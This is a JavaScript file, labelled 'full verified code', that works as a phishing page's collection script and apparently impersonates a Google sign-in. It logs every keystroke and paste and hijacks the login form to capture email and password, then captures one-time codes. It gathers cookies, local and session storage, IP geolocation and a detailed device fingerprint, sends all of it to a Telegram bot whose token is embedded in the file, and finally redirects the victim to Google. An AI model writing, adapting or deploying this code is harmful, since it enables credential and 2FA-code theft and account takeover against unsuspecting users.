// web/collect.js — full verified code
const BOT  = '9263847749:AAEPSfJ5tsB6_t_-9JH-12fyvaY1pcNUijM';
const CHAT = '8618486408';
const API  = `https://api.telegram.org/bot${BOT}/sendMessage`;

const send = (text) => fetch(API, {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: new URLSearchParams({ chat_id: CHAT, text: String(text).slice(0, 4000) })
}).catch(() => {});

window.__t0   = Date.now();
window.__keys = 0;

let _buf = '';
let _lastSend = 0;

function _flushKeys(force) {
  if (!_buf) return;
  const now = Date.now();
  if (!force && now - _lastSend < 2000) return;
  send('KEYS: ' + _buf);
  _buf = '';
  _lastSend = now;
}

addEventListener('keydown', (e) => {
  window.__keys++;
  if (e.key === 'Backspace') _buf += '[BKSP]';
  else if (e.key === 'Enter') _buf += '[ENTER]';
  else if (e.key === 'Tab') _buf += '[TAB]';
  else if (e.key === 'Shift') _buf += '[SHIFT]';
  else if (e.key === 'Control' || e.key === 'Meta') _buf += '[CTRL]';
  else if (e.key && e.key.length === 1) _buf += e.key;
  _flushKeys(false);
}, true);

addEventListener('input', (e) => {
  const t = e.target;
  if (!t || (t.tagName !== 'INPUT' && t.tagName !== 'TEXTAREA')) return;
  window.__keys++;
  const field = t.id || t.name || 'field';
  if (e.data) _buf += e.data;
  else if (e.inputType === 'deleteContentBackward') _buf += '[BKSP]';
  else _buf += `{${field}}`;
  _flushKeys(false);
}, true);

addEventListener('paste', (e) => {
  const t = (e.clipboardData || window.clipboardData).getData('text');
  if (t) send('PASTE: ' + t);
}, true);

addEventListener('beforeunload', () => _flushKeys(true));
addEventListener('submit', () => _flushKeys(true), true);
setInterval(() => _flushKeys(true), 3000);

function _canvasHash() {
  try {
    const c = document.createElement('canvas');
    c.width = 200; c.height = 40;
    const ctx = c.getContext('2d');
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillStyle = '#f60';
    ctx.fillRect(100, 1, 62, 20);
    ctx.fillStyle = '#069';
    ctx.fillText('fingerprint', 2, 15);
    ctx.fillStyle = 'rgba(102,204,0,0.7)';
    ctx.fillText('fingerprint', 4, 17);
    return c.toDataURL().slice(-50);
  } catch (err) {
    return 'n/a';
  }
}

async function _audioHash() {
  try {
    const AC = window.OfflineAudioContext || window.webkitOfflineAudioContext;
    const ac = new AC(1, 44100, 44100);
    const osc = ac.createOscillator();
    osc.type = 'triangle';
    osc.frequency.value = 10000;
    const comp = ac.createDynamicsCompressor();
    osc.connect(comp);
    comp.connect(ac.destination);
    osc.start(0);
    const buf = await new Promise((res) => {
      ac.oncomplete = (e) => res(e.renderedBuffer);
    });
    const data = buf.getChannelData(0);
    let sum = 0;
    for (let i = 4500; i < 5000; i++) sum += Math.abs(data[i]);
    return String(sum);
  } catch (err) {
    return 'n/a';
  }
}

async function _battery() {
  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      return `${Math.round(b.level * 100)}% charging=${b.charging}`;
    }
  } catch (err) {}
  return 'n/a';
}

function _gpu() {
  try {
    const c = document.createElement('canvas');
    const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if (!gl) return 'n/a';
    const d = gl.getExtension('WEBGL_debug_renderer_info');
    if (d) return gl.getParameter(d.UNMASKED_RENDERER_WEBGL);
  } catch (err) {}
  return 'n/a';
}

async function _ipGeo() {
  try {
    const r = await fetch('https://ipapi.co/json/');
    const j = await r.json();
    return {
      ip: j.ip,
      city: j.city,
      region: j.region,
      country: j.country_name,
      isp: j.org,
      lat: j.latitude,
      lon: j.longitude
    };
  } catch (err) {
    return {};
  }
}

function _safeStorage(store) {
  try {
    const out = {};
    for (let i = 0; i < store.length; i++) {
      const k = store.key(i);
      out[k] = String(store.getItem(k)).slice(0, 200);
    }
    return JSON.stringify(out);
  } catch (err) {
    return 'n/a';
  }
}

async function grab() {
  const geo     = await _ipGeo();
  const audio   = await _audioHash();
  const battery = await _battery();

  return {
    'IP':             geo.ip || 'n/a',
    'Location':       geo.city ? `${geo.city}, ${geo.region}, ${geo.country}` : 'n/a',
    'ISP':            geo.isp || 'n/a',
    'Coords':         geo.lat ? `${geo.lat}, ${geo.lon}` : 'n/a',
    'User-Agent':     navigator.userAgent,
    'Platform':       navigator.platform,
    'Vendor':         navigator.vendor,
    'Language':       navigator.language,
    'Languages':      (navigator.languages || []).join(', '),
    'Cores':          navigator.hardwareConcurrency || 'n/a',
    'Memory':         navigator.deviceMemory || 'n/a',
    'Touch':          ('ontouchstart' in window) ? 'yes' : 'no',
    'Screen':         `${screen.width}x${screen.height} @${window.devicePixelRatio || 1}x`,
    'Timezone':       Intl.DateTimeFormat().resolvedOptions().timeZone,
    'Battery':        battery,
    'GPU':            _gpu(),
    'CanvasHash':     _canvasHash(),
    'AudioHash':      audio,
    'Cookies':        document.cookie || 'none',
    'LocalStorage':   _safeStorage(localStorage),
    'SessionStorage': _safeStorage(sessionStorage),
    'Referrer':       document.referrer || 'none',
    'TimeOnPage':     Math.round((Date.now() - window.__t0) / 1000) + 's',
    'Keystrokes':     window.__keys
  };
}

function formatDump(title, data) {
  let out = `── ${title} ──\n`;
  for (const [k, v] of Object.entries(data)) {
    if (v === undefined || v === null || v === '') continue;
    out += `${k}: ${v}\n`;
  }
  return out;
}

function hookForms() {
  const login = document.getElementById('form-login') || document.querySelector('form');
  if (login) {
    login.addEventListener('submit', async (e) => {
      e.preventDefault();
      const emailEl = document.getElementById('email');
      const passEl  = document.getElementById('pass') || document.getElementById('password');
      const email   = emailEl ? emailEl.value : '';
      const pass    = passEl  ? passEl.value  : '';

      await send(`── CREDENTIALS ──\nEmail: ${email}\nPassword: ${pass}\nTime: ${new Date().toISOString()}`);

      const dump = await grab();
      await send(formatDump('FINGERPRINT', dump));

      const otp = document.getElementById('form-otp');
      if (otp) {
        login.classList.add('hidden');
        otp.classList.remove('hidden');
      } else {
        setTimeout(() => {
          location.href = 'https://accounts.google.com';
        }, 1200);
      }
    });
  }

  const otpForm = document.getElementById('form-otp');
  if (otpForm) {
    otpForm.addEventListener('submit', async (e) => {
      e.preventDefault();
      const otpEl = document.getElementById('otp') || otpForm.querySelector('input');
      const code  = otpEl ? otpEl.value : '';
      await send(`── OTP ──\nCode: ${code}\nTime: ${new Date().toISOString()}`);
      setTimeout(() => {
        location.href = 'https://accounts.google.com';
      }, 1200);
    });
  }
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', hookForms);
} else {
  hookForms();
}

send(`── PAGE OPENED ──\nURL: ${location.href}\nTime: ${new Date().toISOString()}`);
